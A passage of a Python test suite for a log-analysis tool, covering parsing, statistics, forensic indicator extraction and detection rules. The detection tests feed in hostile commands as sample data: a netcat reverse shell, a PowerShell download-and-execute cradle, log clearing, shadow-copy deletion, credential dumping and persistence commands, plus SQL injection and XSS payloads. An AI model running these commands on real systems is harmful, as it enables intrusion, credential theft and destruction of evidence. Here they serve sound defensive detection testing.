        self.assertIn(b'type="file"', response.data)

    def test_docs_route(self):
        response = self.client.get("/docs")
        self.assertEqual(response.status_code, 200)
        self.assertIn(b"How to use Log Analyser", response.data)
        self.assertIn(b"Quick start", response.data)

    def test_report_sub_routes_and_views(self):
        from log_analyzer.web import _reports
        response = self.upload_text("2026-10-09T10:00:00Z ERROR disk unavailable")
        self.assertEqual(response.status_code, 200)
        self.assertTrue(_reports)
        report_id = list(_reports.keys())[-1]

        for route, expected_text in [
            (f"/report/{report_id}", b"WHAT THIS LOG SHOWS"),
            (f"/report/{report_id}/charts", b"Activity charts"),
            (f"/report/{report_id}/findings", b"Heuristic indicators"),
            (f"/report/{report_id}/records", b"Log records"),
            (f"/report/{report_id}/forensics", b"Timeline quality"),
            (f"/report/{report_id}/full", b"ANALYSIS OVERVIEW"),
        ]:
            with self.subTest(route=route):
                sub_res = self.client.get(route)
                self.assertEqual(sub_res.status_code, 200)
                self.assertIn(expected_text, sub_res.data)

    def test_nonexistent_report_redirects_to_upload(self):
        response = self.client.get("/report/nonexistent123")
        self.assertEqual(response.status_code, 302)
        self.assertIn("/upload", response.location)

    def test_sample_route_analyzes_and_redirects_to_report(self):
        response = self.client.get("/sample/web")
        self.assertEqual(response.status_code, 302)
        self.assertIn("/report/", response.location)

        follow_res = self.client.get(response.location)
        self.assertEqual(follow_res.status_code, 200)
        self.assertIn(b"web_server_access.log", follow_res.data)
        self.assertIn(b"WHAT THIS LOG SHOWS", follow_res.data)

    def test_invalid_sample_route_redirects_to_upload(self):
        response = self.client.get("/sample/nonexistent_sample")
        self.assertEqual(response.status_code, 302)
        self.assertIn("/upload", response.location)


class NormalizedFieldExtractionTests(unittest.TestCase):
    """Fields the sample corpus clearly contains must reach the event model."""

    def test_windows_cbs_component_becomes_process(self):
        entry = parse_log_line(
            "2016-09-28 04:30:30, Info                  CBS    Loaded Servicing Stack",
            1,
        )
        self.assertEqual((entry.source, entry.process), ("windows", "CBS"))

    def test_windows_failure_level_maps_to_error(self):
        entry = parse_log_line("2016-09-28 04:30:30, Failure  CBS    update failed", 1)
        self.assertEqual(entry.level, "ERROR")

    def test_apache_error_extracts_client_address_and_module(self):
        entry = parse_log_line(
            "[Sun Dec 04 04:47:44 2005] [error] [client 10.0.0.9] mod_jk child in error state",
            1,
        )
        self.assertEqual(entry.source, "apache")
        self.assertEqual(entry.ip, "10.0.0.9")
        self.assertEqual(entry.process, "mod_jk")
        self.assertEqual(entry.level, "ERROR")

    def test_android_extracts_tag_pid_and_tid(self):
        entry = parse_log_line(
            "03-17 16:13:38.811  1702  2395 D WindowManager: printFreezingDisplayLogs", 1
        )
        self.assertEqual(entry.process, "WindowManager")
        self.assertEqual(entry.extra, {"pid": "1702", "tid": "2395"})
        self.assertEqual(entry.message, "printFreezingDisplayLogs")

    def test_hdfs_component_block_id_and_timestamp_are_normalized(self):
        entry = parse_log_line(
            "081109 203615 148 INFO dfs.DataNode$PacketResponder: PacketResponder 1 "
            "for block blk_38865049064139660 terminating",
            1,
        )
        self.assertEqual(entry.process, "dfs.DataNode$PacketResponder")
        self.assertEqual(entry.extra["block_id"], "blk_38865049064139660")
        # YYMMDD HHMMSS becomes a chartable timestamp.
        self.assertEqual(entry.timestamp, "2008-11-09 20:36:15")

    def test_spark_component_and_timestamp_are_normalized(self):
        entry = parse_log_line(
            "17/06/09 20:10:40 INFO executor.CoarseGrainedExecutorBackend: handlers",
            1,
        )
        self.assertEqual(entry.process, "executor.CoarseGrainedExecutorBackend")
        self.assertEqual(entry.timestamp, "2017-06-09 20:10:40")

    def test_zookeeper_class_survives_nested_brackets_in_the_thread_label(self):
        entry = parse_log_line(
            "2015-07-29 17:41:44,747 - INFO  [QuorumPeer[myid=1]/"
            "0:0:0:0:0:0:0:0:2181:FastLeaderElection@774] - Notification time out: 3200",
            1,
        )
        self.assertEqual(entry.process, "FastLeaderElection")
        self.assertEqual(entry.message, "Notification time out: 3200")

    def test_healthapp_normalizes_timestamp_and_process(self):
        entry = parse_log_line("20171223-22:15:29:606|Step_LSC|30002312|onStandStepChanged", 1)
        self.assertEqual(entry.process, "Step_LSC")
        self.assertEqual(entry.timestamp, "2017-12-23 22:15:29")
        self.assertEqual(entry.extra["session"], "30002312")

    def test_hadoop_extracts_class_and_thread(self):
        entry = parse_log_line(
            "2015-10-18 18:01:47,978 INFO [main] "
            "org.apache.hadoop.mapreduce.v2.app.MRAppMaster: Created MRAppMaster",
            1,
        )
        self.assertEqual(entry.process, "org.apache.hadoop.mapreduce.v2.app.MRAppMaster")
        self.assertEqual(entry.extra["thread"], "main")

    def test_bgl_extracts_host_process_and_timestamp(self):
        entry = parse_log_line(
            "- 1117838570 2005.06.03 R02-M1-N0-C:J12-U11 "
            "2005-06-03-15.42.50.675872 R02-M1-N0-C:J12-U11 RAS KERNEL INFO "
            "instruction cache parity error corrected",
            1,
        )
        self.assertEqual(entry.host, "R02-M1-N0-C:J12-U11")
        self.assertEqual(entry.process, "RAS")
        self.assertEqual(entry.timestamp, "2005-06-03 15:42:50")
        self.assertEqual(entry.level, "INFO")

    def test_hpc_extracts_node_and_component_but_not_numeric_id_columns(self):
        named = parse_log_line(
            "134681 node-246 unix.hw state_change.unavailable 1077804742 1 Component unavailable",
            1,
        )
        numeric = parse_log_line(
            "2566692 1897 boot_cmd success 1073991950 1 Command completed", 2
        )
        self.assertEqual(named.host, "node-246")
        self.assertEqual(named.process, "unix.hw")
        self.assertIsNone(numeric.host)
        self.assertEqual(numeric.process, "boot_cmd")
        # Epoch seconds are interpreted as UTC and documented as such.
        self.assertEqual(named.timestamp, "2004-02-26 14:12:22")

    def test_openstack_extracts_service_pid_and_web_status(self):
        entry = parse_log_line(
            'nova-api.log.1.2017-05-16_13:53:08 2017-05-16 00:00:00.008 25746 INFO '
            'nova.osapi_compute.wsgi.server [req-id] 10.11.10.1 '
            '"GET /v2/servers HTTP/1.1" status: 404 len: 123',
            1,
        )
        self.assertEqual(entry.process, "nova.osapi_compute.wsgi.server")
        self.assertEqual(entry.extra["pid"], "25746")
        self.assertEqual(entry.status_code, 404)
        self.assertEqual(entry.level, "WARNING")

    def test_apache_access_extracts_logged_in_user_and_request_extras(self):
        entry = parse_log_line(
            '192.0.2.4 - alice [10/Oct/2026:10:00:00 +0000] "GET /health HTTP/1.1" 200 12',
            1,
        )
        self.assertEqual(entry.username, "alice")
        self.assertEqual(entry.http_method, "GET")
        self.assertEqual(entry.http_path, "/health")
        self.assertEqual(entry.extra["protocol"], "HTTP/1.1")

    def test_apache_access_dash_user_is_not_reported_as_a_username(self):
        entry = parse_log_line(
            '192.0.2.4 - - [10/Oct/2026:10:00:00 +0000] "GET / HTTP/1.1" 200 12', 1
        )
        self.assertIsNone(entry.username)


class TimeBucketTests(unittest.TestCase):
    def test_supported_timestamp_shapes_bucket_to_the_hour(self):
        cases = {
            "2015-07-29 17:41:44,747": "2015-07-29 17:00",
            "2016-09-28 04:30:30": "2016-09-28 04:00",
            "2026-10-09T12:00:00Z": "2026-10-09 12:00",
            "10/Oct/2026:10:00:00 +0000": "2026-10-10 10:00",
            "Sun Dec 04 04:47:44 2005": "2005-12-04 04:00",
        }
        for raw, expected in cases.items():
            with self.subTest(timestamp=raw):
                self.assertEqual(time_bucket(raw), expected)

    def test_unparseable_and_missing_timestamps_return_none(self):
        self.assertIsNone(time_bucket(None))
        self.assertIsNone(time_bucket(""))
        self.assertIsNone(time_bucket("not a timestamp"))
        # A syslog timestamp with no year cannot be placed on a calendar.
        self.assertIsNone(time_bucket("Dec 24 06:55:46"))


class StatisticsEngineTests(unittest.TestCase):
    def test_field_report_counts_present_missing_and_top_values(self):
        stats = FieldStatistics()
        for fields in ({"a": "1"}, {"b": "2"}, {"a": "3"}):
            stats.observe(fields)
        report = stats.to_dict()
        self.assertEqual(report["observed_events"], 3)
        by_field = {field["field"]: field for field in report["fields"]}
        # present + missing always equals the number of observed events.
        for field in report["fields"]:
            self.assertEqual(field["present"] + field["missing"], 3)
        self.assertEqual(by_field["a"]["present"], 2)
        self.assertEqual(by_field["a"]["missing"], 1)
        self.assertEqual(by_field["a"]["distinct"], 2)
        self.assertFalse(by_field["a"]["distinct_is_minimum"])

    def test_distinct_cap_is_reported_as_a_minimum_not_hidden(self):
        stats = FieldStatistics(max_distinct=3)
        for index in range(10):
            stats.observe({"host": f"host-{index}"})
        field = stats.to_dict()["fields"][0]
        self.assertEqual(field["present"], 10)
        self.assertEqual(field["distinct"], 3)
        self.assertTrue(field["distinct_is_minimum"])
        self.assertEqual(field["untracked_events"], 7)
        # Values not tracked are still accounted for in the totals.
        self.assertEqual(field["other_count"], 7)

    def test_crosstab_totals_are_exact(self):
        report = analyze_text(
            "\n".join([
                '192.0.2.1 - - [09/Oct/2026:10:00:00 +0000] "GET /a HTTP/1.1" 200 1',
                '192.0.2.1 - - [09/Oct/2026:10:01:00 +0000] "GET /b HTTP/1.1" 404 1',
                '192.0.2.2 - - [09/Oct/2026:10:02:00 +0000] "GET /c HTTP/1.1" 404 1',
                '198.51.100.9 - - [09/Oct/2026:10:03:00 +0000] "GET /d HTTP/1.1" 500 1',
            ])
        ).statistics
        cross = next(
            item for item in cross_tabs(report)
            if item["row_field"] == "ip" and item["col_field"] == "status_code"
        )
        self.assertEqual(cross["grand_total"], 4)
        self.assertEqual(sum(row["total"] for row in cross["rows"]), 4)
        self.assertEqual(sum(cross["col_totals"]), 4)
        self.assertEqual(cross["skipped_missing"], 0)

    def test_crosstab_groups_long_tails_and_keeps_totals_exact(self):
        engine = StatisticsEngine(crosstab_pairs=(("ip", "level"),), max_crosstab_rows=2)
        for index in range(5):
            entry = parse_log_line(
                f'{{"ip":"10.0.0.{index}","level":"INFO","message":"m"}}', index + 1
            )
            engine.observe(entry)
        cross = engine.to_dict()["crosstabs"][0]
        self.assertTrue(cross["rows_truncated"])
        self.assertEqual(cross["grand_total"], 5)
        self.assertEqual(sum(row["total"] for row in cross["rows"]), 5)
        self.assertIn("(other)", [row["value"] for row in cross["rows"]])

    def test_crosstab_reports_records_that_lacked_a_field(self):
        engine = StatisticsEngine(crosstab_pairs=(("ip", "level"),))
        engine.observe(parse_log_line('{"ip":"10.0.0.1","level":"INFO","message":"m"}', 1))
        engine.observe(parse_log_line('{"level":"INFO","message":"no address"}', 2))
        cross = engine.to_dict()["crosstabs"][0]
        self.assertEqual(cross["grand_total"], 1)
        self.assertEqual(cross["skipped_missing"], 1)

    def test_cross_reference_pairs_without_data_are_omitted(self):
        report = analyze_text("2026-10-09 10:00:00 INFO service started")
        pairs = {
            (cross["row_field"], cross["col_field"])
            for cross in report.statistics["crosstabs"]
        }
        # This input has no addresses, users or hosts, so those matrices are
        # omitted rather than rendered as empty tables.
        self.assertNotIn(("ip", "level"), pairs)
        self.assertNotIn(("username", "level"), pairs)
        self.assertNotIn(("host", "level"), pairs)
        # Every record has a parser source and a level.
        self.assertIn(("source", "level"), pairs)
        self.assertGreater(report.statistics["crosstab_pairs_evaluated"], 0)

    def test_statistics_are_part_of_report_serialization(self):
        report = analyze_text('{"host":"edge-1","level":"ERROR","message":"disk full"}')
        serialized = report.to_dict()
        self.assertIn("statistics", serialized)
        fields = {item["field"]: item for item in serialized["statistics"]["fields"]["fields"]}
        self.assertEqual(fields["host"]["top"][0]["value"], "edge-1")
        self.assertEqual(fields["level"]["top"][0]["value"], "ERROR")


class MultiSourceAnalysisTests(unittest.TestCase):
    def test_analyze_sources_keeps_per_file_line_numbers_and_attribution(self):
        report = analyze_sources([
            ("alpha.log", [
                "2026-10-09T10:00:00Z INFO one\n",
                "2026-10-09T10:00:01Z INFO two\n",
            ]),
            ("beta.log", ["2026-10-09T10:05:00Z ERROR three\n"]),
        ])
        self.assertEqual(report.total_lines, 3)
        self.assertEqual(report.input_files, ["alpha.log", "beta.log"])
        self.assertEqual(report.input_file_records, [2, 1])
        self.assertEqual(
            [row["line_number"] for row in report.event_rows], [1, 2, 1]
        )
        self.assertEqual(
            [row["file"] for row in report.event_rows],
            ["alpha.log", "alpha.log", "beta.log"],
        )

    def test_file_field_is_reported_by_the_statistics_engine(self):
        report = analyze_sources([
            ("alpha.log", ["INFO one\n"]),
            ("alpha.log", ["INFO two\n"]),
            ("beta.log", ["INFO three\n"]),
        ])
        fields = {item["field"]: item for item in report.statistics["fields"]["fields"]}
        tops = {row["value"]: row["count"] for row in fields["file"]["top"]}
        self.assertEqual(tops, {"alpha.log": 2, "beta.log": 1})

    def test_analyze_log_files_streams_several_paths(self):
        with tempfile.TemporaryDirectory() as temp_directory:
            first = Path(temp_directory) / "one.log"
            second = Path(temp_directory) / "two.log"
            first.write_text("2026-10-09T10:00:00Z INFO first\n", encoding="utf-8")
            second.write_text("2026-10-09T11:00:00Z ERROR second\n", encoding="utf-8")
            report = analyze_log_files([first, second])

        self.assertEqual(report.total_lines, 2)
        self.assertEqual(report.input_files, ["one.log", "two.log"])
        self.assertEqual(report.levels["ERROR"], 1)
        self.assertEqual(
            report.time_buckets, {"2026-10-09 10:00": 1, "2026-10-09 11:00": 1}
        )

    def test_analyze_log_files_validates_every_path_before_reading(self):
        with tempfile.TemporaryDirectory() as temp_directory:
            good = Path(temp_directory) / "good.log"
            good.write_text("INFO ok\n", encoding="utf-8")
            with self.assertRaises(FileNotFoundError):
                analyze_log_files([good, Path(temp_directory) / "missing.log"])
            with self.assertRaises(IsADirectoryError):
                analyze_log_files([good, Path(temp_directory)])
        with self.assertRaises(ValueError):
            analyze_log_files([])

    def test_analyze_lines_records_the_supplied_file_name(self):
        report = analyze_lines(["INFO one\n"], file="named.log")
        self.assertEqual(report.input_files, ["named.log"])
        self.assertEqual(report.event_rows[0]["file"], "named.log")


class RuleCatalogTests(unittest.TestCase):
    """The catalog is data, so its invariants are worth asserting directly."""

    def test_rule_ids_are_unique_and_patterns_are_present(self):
        ids = [rule.rule_id for rule in RULES]
        self.assertEqual(len(ids), len(set(ids)), "duplicate rule_id in the catalog")
        for rule in RULES:
            with self.subTest(rule=rule.rule_id):
                self.assertTrue(rule.pattern.pattern)
                self.assertTrue(rule.title)
                self.assertTrue(rule.rationale, "every rule must explain itself")
                self.assertTrue(rule.recommendation)

    def test_severity_category_and_confidence_values_are_known(self):
        for rule in RULES:
            with self.subTest(rule=rule.rule_id):
                self.assertIn(rule.severity, {"CRITICAL", "HIGH", "MEDIUM", "LOW"})
                self.assertIn(rule.category, CATEGORY_LABELS)
                self.assertIn(rule.confidence, CONFIDENCE_LABELS)

    def test_every_mitre_mapping_is_declared_and_justified(self):
        for rule in RULES:
            for technique, justification in rule.mitre:
                with self.subTest(rule=rule.rule_id, technique=technique):
                    self.assertIn(technique, MITRE_TECHNIQUES)
                    self.assertTrue(
                        justification.strip(),
                        "a MITRE mapping without a justification must not be added",
                    )

    def test_rules_without_a_defensible_mapping_carry_none(self):
        # These match wording that does not establish a technique.
        for rule_id in ("access-control", "malware-or-exploit", "suspicious-http-method"):
            rule = RULE_BY_ID[rule_id]
            with self.subTest(rule=rule_id):
                self.assertEqual(rule.mitre, ())

    def test_every_rule_pattern_has_a_compiled_object(self):
        for rule in RULES:
            with self.subTest(rule=rule.rule_id):
                self.assertIsInstance(rule.pattern, re.Pattern)


class AntiForensicsDetectionTests(unittest.TestCase):
    """Anti-forensic and defense-evasion detections, with the expected rule."""

    CASES = (
        ("wevtutil cl Security", "log-clearing"),
        ("The audit log was cleared.", "log-clearing"),
        ("Clear-EventLog -LogName Security", "log-clearing"),
        ("auditpol /clear /y", "audit-policy-tampering"),
        (
            "Set-MpPreference -DisableRealtimeMonitoring $true",
            "security-tool-disabled",
        ),
        ("systemctl stop auditd", "security-tool-disabled"),
        ("setenforce 0", "security-tool-disabled"),
        ("netsh advfirewall set allprofiles state off", "security-tool-disabled"),
        ("history -c", "evidence-deletion"),
        ("rm -f /home/alice/.bash_history", "evidence-deletion"),
        ("shred -u /var/log/secure", "evidence-deletion"),
        ("vssadmin delete shadows /all /quiet", "shadow-copy-deletion"),
        ("wbadmin delete catalog -quiet", "shadow-copy-deletion"),
        ("timestomp C:\\Windows\\Temp\\x.exe -z", "timestomping"),
        ("mimikatz sekurlsa::logonpasswords", "credential-dumping"),
        ("cat /etc/shadow > /tmp/dump", "credential-dumping"),
        ("nc -e /bin/sh 203.0.113.9 4444", "reverse-shell-or-c2"),
        (
            "powershell -nop -c \"IEX (New-Object Net.WebClient).DownloadString('http://x/y')\"",
            "reverse-shell-or-c2",
        ),
        ("schtasks /create /tn Updater /tr C:\\Temp\\a.exe /sc onlogon", "persistence-mechanism"),
        ("reg add HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v X /d a.exe", "persistence-mechanism"),
        ("dropped file /var/www/html/shell.php", "webshell-indicator"),
    )

    def test_anti_forensic_commands_match_their_rule(self):
        for line, expected in self.CASES:
            with self.subTest(line=line[:48]):
                report = analyze_text(line)
                self.assertTrue(
                    report.suspicious_events,
                    f"no rule matched: {line!r}",
                )
                self.assertEqual(report.suspicious_events[0]["rule_id"], expected)

    def test_anti_forensic_alerts_are_reported_as_defense_evasion(self):
        report = analyze_text("wevtutil cl Security")
        event = report.suspicious_events[0]
        self.assertEqual(event["category"], "defense-evasion")
        self.assertEqual(event["severity"], "HIGH")
        self.assertTrue(event["rationale"])
        techniques = {item["technique"] for item in event["mitre"]}
        self.assertIn("T1070.001", techniques)
        for item in event["mitre"]:
            self.assertTrue(item["justification"])
            self.assertTrue(item["name"])

    def test_multiple_evasion_mechanisms_create_a_correlated_finding(self):
        report = analyze_text(
            "\n".join([
                "wevtutil cl Security",
                "auditpol /clear /y",
                "history -c",
            ])
        )
        rule_ids = {finding["rule_id"] for finding in report.findings}
        self.assertIn("defense-evasion-cluster", rule_ids)
        cluster = next(
            f for f in report.findings if f["rule_id"] == "defense-evasion-cluster"
        )
        self.assertEqual(cluster["severity"], "HIGH")
        self.assertGreaterEqual(len(cluster["rule_ids"]), 2)
        self.assertIn("T1070", {m["technique"] for m in cluster["mitre"]})

    def test_single_evasion_action_does_not_create_a_cluster(self):
        report = analyze_text("wevtutil cl Security")
        rule_ids = {finding["rule_id"] for finding in report.findings}
        self.assertNotIn("defense-evasion-cluster", rule_ids)

    def test_hadoop_retry_policy_sleep_wording_is_not_sql_injection(self):
        # Regression: "FixedSleep(maxRetries=10, sleepTime=1000)" matched a loose
        # "sleep(" pattern and produced 146 HIGH alerts on a benign Hadoop log.
        line = (
            "2015-10-18 18:06:03,856 INFO [RMCommunicator Allocator] "
            "org.apache.hadoop.ipc.Client: Retrying connect to server: msra-sa-41:8030. "
            "Already tried 0 time(s); retry policy is "
            "RetryUpToMaximumCountWithFixedSleep(maxRetries=10, sleepTime=1000 MILLISECONDS)"
        )
        report = analyze_text(line)
        self.assertEqual(
            [event["rule_id"] for event in report.suspicious_events],
            [],
            "benign retry-policy wording must not be reported as injection",
        )

    def test_real_sql_injection_shapes_still_match(self):
        cases = (
            "GET /x?id=1 UNION SELECT password FROM users",
            "GET /x?id=1' OR 1=1--",
            "GET /x?id=1 AND SLEEP(5)",
            "GET /x?id=1;WAITFOR DELAY '0:0:5'",
        )
        for line in cases:
            with self.subTest(line=line):
                report = analyze_text(line)
                self.assertTrue(report.suspicious_events)
                self.assertEqual(report.suspicious_events[0]["rule_id"], "sql-injection")

    def test_script_payload_matches_cross_site_scripting(self):
        report = analyze_text("GET /x?q=<script>alert(1)</script> HTTP/1.1 200")
        self.assertEqual(report.suspicious_events[0]["rule_id"], "cross-site-scripting")
        self.assertEqual(report.suspicious_events[0]["severity"], "HIGH")

    def test_metadata_service_access_log_is_not_high_severity(self):
        # Regression: the metadata service's own access log was reported as SSRF.
        line = (
            "nova-api.log.1.2017-05-16_13:53:08 2017-05-16 00:00:59.130 25799 INFO "
            'nova.metadata.wsgi.server [-] 10.11.21.123 "GET /latest/meta-data/ HTTP/1.1" '
            "status: 200 len: 123"
        )
        report = analyze_text(line)
        event = report.suspicious_events[0]
        self.assertEqual(event["rule_id"], "cloud-metadata-path-reference")
        self.assertEqual(event["severity"], "MEDIUM")
        self.assertNotEqual(report.risk_level, "HIGH")

    def test_link_local_metadata_address_is_still_high_severity(self):
        report = analyze_text("GET http://169.254.169.254/latest/meta-data/ from 192.0.2.4")
        self.assertEqual(report.suspicious_events[0]["rule_id"], "server-side-request-forgery")
        self.assertEqual(report.suspicious_events[0]["severity"], "HIGH")
        self.assertEqual(report.risk_level, "HIGH")

    def test_sshd_reverse_dns_wording_is_not_flagged_as_high(self):
        # sshd prints this when reverse DNS fails. It is routine, and flagging
        # it HIGH made every SSH log look like an incident.
        line = (
            "Dec 24 06:55:46 LabSZ sshd[24200]: reverse mapping checking getaddrinfo "
            "for ns.example.com [203.0.113.9] failed - POSSIBLE BREAK-IN ATTEMPT!"
        )
        report = analyze_text(line)
        high = [
            event
            for event in report.suspicious_events
            if event["severity"] in {"HIGH", "CRITICAL"}
        ]
        self.assertEqual(high, [])
        self.assertEqual(report.risk_level, "LOW")


class ForensicsTests(unittest.TestCase):
    def test_indicator_extraction_covers_the_supported_kinds(self):
        text = (
            "connect to http://evil.example.com/dropper.exe and evil.example.net "
            "from 203.0.113.9 or 2001:db8::1 mail ops@example.org "
            "sha256 275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f "
            "md5 5d41402abc4b2a76b9719d911017c592 "
            "path C:\\Windows\\Temp\\a.exe /etc/shadow /var/log/auth.log "
            "key HKLM\\Software\\Run agent \"Mozilla/5.0 (X11; Linux)\""
        )
        found = extract_indicators(text)
        self.assertIn("http://evil.example.com/dropper.exe", found["url"])
        self.assertIn("evil.example.net", found["domain"])
        self.assertIn("203.0.113.9", found["ipv4"])
        self.assertIn("2001:db8::1", found["ipv6"])
        self.assertIn("ops@example.org", found["email"])
        self.assertIn(
            "275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f",
            found["sha256"],
        )
        self.assertIn("5d41402abc4b2a76b9719d911017c592", found["md5"])
        self.assertIn("/etc/shadow", found["unix_path"])
        self.assertIn("HKLM\\Software\\Run", found["registry_key"])

    def test_indicator_extraction_does_not_flag_ordinary_words_as_domains(self):
        found = extract_indicators("Loaded hdfs.DataNode$PacketResponder for main")
        self.assertNotIn("domain", found)

    def test_gated_extraction_matches_ungated_extraction(self):
        # The gates are cheap necessary conditions. This asserts they never
        # change the result, across both positive and negative inputs.
        from log_analyzer import forensics as fx

        samples = [
            "http://a.example.com/x 203.0.113.9 ops@example.org",
            "sha1 5baa61e4c9b93f3f0682250b6cf8331b7ee68fd8 and C:\\Temp\\a.exe",
            "HKLM\\System\\CurrentControlSet\\Services\\X /etc/passwd /home/a/.ssh/id_rsa",
            '"Mozilla/5.0 (Windows NT 10.0)" /usr/local/bin/agent',
            "plain message with no indicators at all",
            "hdfs.DataNode$PacketResponder: block blk_123 terminating",
            "",
        ]

        def ungated(text):
            result = {}
            for kind, pattern in (
                ("url", fx._URL_PATTERN),
                ("domain", fx._DOMAIN_PATTERN),
                ("ipv4", fx._IPV4_PATTERN),
                ("ipv6", fx._IPV6_PATTERN),
                ("email", fx._EMAIL_PATTERN),
                ("sha256", fx._SHA256_PATTERN),
                ("sha1", fx._SHA1_PATTERN),
                ("md5", fx._MD5_PATTERN),
                ("windows_path", fx._WINDOWS_PATH_PATTERN),
                ("unix_path", fx._UNIX_PATH_PATTERN),
                ("registry_key", fx._REGISTRY_PATTERN),
                ("user_agent", fx._USER_AGENT_PATTERN),
            ):
                values = set()
                for match in pattern.finditer(text):
                    value = fx._clean(match.group(0))
                    if value:
                        values.add(value)
                if values:
                    result[kind] = values
            # Domain extraction deliberately excludes text already taken as a URL.
            for url in result.get("url", set()):
                result["domain"] = {
                    value
                    for value in result.get("domain", set())
                    if value not in url
                }
            if not result.get("domain"):
                result.pop("domain", None)
            return result

        for sample in samples:
            with self.subTest(sample=sample[:40]):
                self.assertEqual(extract_indicators(sample), ungated(sample))

    def test_indicator_store_counts_and_bounds(self):
        store = IndicatorStore(max_per_kind=2)
        for index in range(4):
            entry = parse_log_line(
                f'{{"message":"beacon to http://c2-{index}.example.com/x"}}', index + 1
            )
            store.observe(entry)
        report = store.to_dict()
        group = next(g for g in report["kinds"] if g["kind"] == "url")
        self.assertEqual(group["distinct"], 2)
        self.assertTrue(group["distinct_capped"])
        self.assertEqual(group["untracked_occurrences"], 2)

    def test_indicator_store_records_first_and_last_line(self):
        store = IndicatorStore()
        store.observe(parse_log_line('{"message":"hit http://a.example.com/x"}', 3))
        store.observe(parse_log_line('{"message":"hit http://a.example.com/x"}', 9))
        value = store.to_dict()["kinds"][0]["values"][0]
        self.assertEqual((value["first_line"], value["last_line"]), (3, 9))
        self.assertEqual(value["count"], 2)

    def test_entity_timeline_reports_first_and_last_observation(self):
        report = analyze_text("\n".join([
            '{"timestamp":"2026-10-09T10:00:00Z","ip":"198.51.100.7",'
            '"username":"alice","message":"one"}',
            '{"timestamp":"2026-10-09T11:30:00Z","ip":"198.51.100.7",'
            '"username":"alice","message":"two"}',
        ]))
        groups = report.forensics["entities"]["groups"]
        self.assertTrue(groups)
        ips = next(group for group in groups if group["kind"] == "ip")
        entity = ips["entities"][0]
        self.assertEqual(entity["value"], "198.51.100.7")
        self.assertEqual(entity["occurrences"], 2)
        self.assertEqual(entity["first_line"], 1)
        self.assertEqual(entity["last_line"], 2)
        self.assertEqual(entity["first_timestamp"], "2026-10-09T10:00:00Z")
        self.assertEqual(entity["last_timestamp"], "2026-10-09T11:30:00Z")

        accounts = next(group for group in groups if group["kind"] == "username")
        self.assertEqual(accounts["entities"][0]["value"], "alice")

    def test_timeline_quality_detects_out_of_order_records(self):
        report = analyze_text("\n".join([
            "2026-10-09T10:00:00Z INFO one",
            "2026-10-09T12:00:00Z INFO two",
            "2026-10-09T09:00:00Z INFO three",
        ]))
        quality = report.forensics["timeline_quality"]
        self.assertEqual(quality["out_of_order"], 1)
        self.assertEqual(quality["parsed_timestamps"], 3)
        self.assertEqual(quality["largest_gap_seconds"], 7200)

    def test_out_of_order_records_produce_a_low_severity_quality_finding(self):
        report = analyze_text("\n".join([
            "2026-10-09T10:00:00Z INFO one",
            "2026-10-09T09:00:00Z INFO earlier",
        ]))
        finding = next(
            f for f in report.findings if f["rule_id"] == "timeline-out-of-order"
        )
        self.assertEqual(finding["severity"], "LOW")
        self.assertEqual(finding["category"], "evidence-quality")
        # A data-quality note must not raise the risk rating.
        self.assertEqual(report.risk_level, "LOW")

    def test_continuity_gap_is_reported_without_raising_risk(self):
        report = analyze_text("\n".join([
            "2026-10-09T10:00:00Z INFO one",
            "2026-10-09T20:00:00Z INFO ten hours later",
        ]))
        finding = next(
            f for f in report.findings if f["rule_id"] == "log-continuity-gap"
        )
        self.assertEqual(finding["severity"], "LOW")
        self.assertEqual(report.risk_level, "LOW")

    def test_file_digest_matches_independently_computed_sha256(self):
        with tempfile.TemporaryDirectory() as temp_directory:
            path = Path(temp_directory) / "evidence.log"
            payload = b"2026-10-09T10:00:00Z INFO one\n2026-10-09T10:01:00Z ERROR two\n"
            path.write_bytes(payload)
            report = analyze_log_files([path])
            expected = hashlib.sha256(payload).hexdigest()

        self.assertEqual(len(report.input_integrity), 1)
        record = report.input_integrity[0]
        self.assertEqual(record["digest"], expected)
        self.assertEqual(record["bytes"], len(payload))
        self.assertEqual(record["algorithm"], "sha256")
        self.assertEqual(record["file"], "evidence.log")

    def test_digest_is_per_file_and_streamed(self):
        with tempfile.TemporaryDirectory() as temp_directory:
            first = Path(temp_directory) / "a.log"
            second = Path(temp_directory) / "b.log"
            first.write_bytes(b"INFO a\n")
            second.write_bytes(b"INFO b\n")
            report = analyze_log_files([first, second])
            expected = hashlib.sha256(b"INFO b\n").hexdigest()

        by_name = {item["file"]: item for item in report.input_integrity}
        self.assertEqual(by_name["b.log"]["digest"], expected)
        self.assertNotEqual(by_name["a.log"]["digest"], by_name["b.log"]["digest"])

    def test_report_records_the_analysis_window(self):
        report = analyze_text("INFO one")
        self.assertIsNotNone(report.analysis_started_at)
        self.assertIsNotNone(report.analysis_completed_at)
        self.assertIn("analysis_started_at", report.to_dict())


SEVERITY_ORDER = {"CRITICAL": 5, "HIGH": 4, "MEDIUM": 3, "LOW": 2, "INFO": 1}


class TemplateDataIntegrityTests(unittest.TestCase):
    """A Jinja reference to a missing key renders as nothing, not an error.

    That is how the report ended up saying "records with usable timestamps"
    with a blank number. This asserts every report.<key> used inside a Jinja
    block actually exists in the serialized report.
    """

    TEMPLATE = Path(__file__).resolve().parents[1] / "src/log_analyzer/templates/report.html"

    def setUp(self):
        self.client = create_app({"TESTING": True}).test_client()

    def test_every_report_key_used_in_the_template_exists(self):
        source = self.TEMPLATE.read_text(encoding="utf-8")
        # Only Jinja blocks count: the JavaScript legitimately contains the
        # literal string "report.json" in an export filename.
        blocks = re.findall(r"\{\{(.*?)\}\}|\{%(.*?)%\}", source, re.DOTALL)
        jinja_text = "\n".join(part for pair in blocks for part in pair)
        referenced = sorted(set(re.findall(r"\breport\.([A-Za-z_][A-Za-z0-9_]*)", jinja_text)))
        self.assertTrue(referenced, "no report.<key> references found; check the regex")

        report = analyze_text(
            '192.0.2.4 - - [09/Oct/2026:10:12:13 +0000] "GET /.env HTTP/1.1" 404 4\n'
            "2026-10-09T10:00:00Z ERROR disk unavailable\n"
        )
        available = set(report.to_dict())
        missing = [name for name in referenced if name not in available]
        self.assertEqual(
            missing,
            [],
            f"template references report keys that to_dict() does not provide: {missing}",
        )

    def test_timestamped_count_renders_instead_of_a_blank(self):
        response = self.client.post(
            "/analyze",
            data={
                "log_file": (
                    io.BytesIO(
                        b"2026-10-09T10:00:00Z INFO one\n2026-10-09T11:00:00Z INFO two\n"
                    ),
